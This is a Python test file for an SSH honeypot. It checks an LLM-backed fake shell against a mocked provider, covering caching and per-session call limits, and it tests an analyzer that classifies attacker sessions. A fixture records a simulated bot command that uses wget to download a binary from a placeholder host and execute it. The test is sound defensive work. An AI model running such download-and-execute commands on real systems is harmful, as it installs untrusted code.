"""Prueba del camino con LLM usando un proveedor simulado (no gasta crédito).
Uso:  python -m tests.test_llm
"""
import asyncio
import os
import tempfile
import time
from pathlib import Path

os.environ.update(LLM_PROVIDER="openai", LLM_API_KEY="test", LLM_MAX_CALLS_PER_SESSION="2",
                  DATA_DIR=tempfile.mkdtemp())

from app import analyzer  # noqa: E402
from app.config import load_settings  # noqa: E402
from app.fake_fs import FakeFS, load_honeytokens  # noqa: E402
from app.fake_shell import FakeShell  # noqa: E402
from app.llm import LLMClient, clean_output  # noqa: E402


class Host:
    llm_calls = 0

    def emit(self, *_: object) -> None: ...


async def main() -> None:
    llm = LLMClient(load_settings())
    calls: list[str] = []

    async def fake_complete(system: str, user: str, max_tokens: int) -> str:
        calls.append(user)
        if "JSON" in user:
            return '```json\n{"resumen": "Bot que descargó un binario.", "tipo": "bot", "intencion": "malware", "riesgo": 5}\n```'
        return "```\nUSER  PID %CPU\nroot    1  0.0 /sbin/init\n```"

    llm.complete = fake_complete  # type: ignore[method-assign]
    sh = FakeShell(fs=FakeFS.template(load_honeytokens(Path(tempfile.mkdtemp()))), username="root",
                   hostname="srv-prod-01", llm=llm, host=Host(), interactive=True)
    a = await sh.run("journalctl -xe")
    b = await sh.run("journalctl -xe")         # caché
    await sh.run("dmesg | tail")               # 2ª llamada
    d = await sh.run("lsof -i")                # límite por sesión -> fallback vacío
    assert a == b == "USER  PID %CPU\nroot    1  0.0 /sbin/init\n", repr(a)
    assert len(calls) == 2, calls
    assert d == "", repr(d)
    assert clean_output("__EMPTY__") == ""
    print("OK shell con LLM: salida limpia, caché y límite por sesión")

    t = time.time()
    facts = analyzer.SessionFacts(
        ip="203.0.113.5", country="Rusia", username="root", password="123456", logged_in=True,
        attempts=1, pty=False, exec_mode=True, login_ts=t, started=t, ended=t + 3,
        client_version="SSH-2.0-Go", commands=[(t + 0.2, "cd /tmp; wget http://example.test/bin; ./bin")],
        downloads=["http://example.test/bin"],
    )
    res = await analyzer.analyze(facts, llm)
    assert res["ai"] and res["tipo"] == "bot" and res["riesgo"] == 5, res
    print("OK resumen IA parseado:", res)


asyncio.run(main())
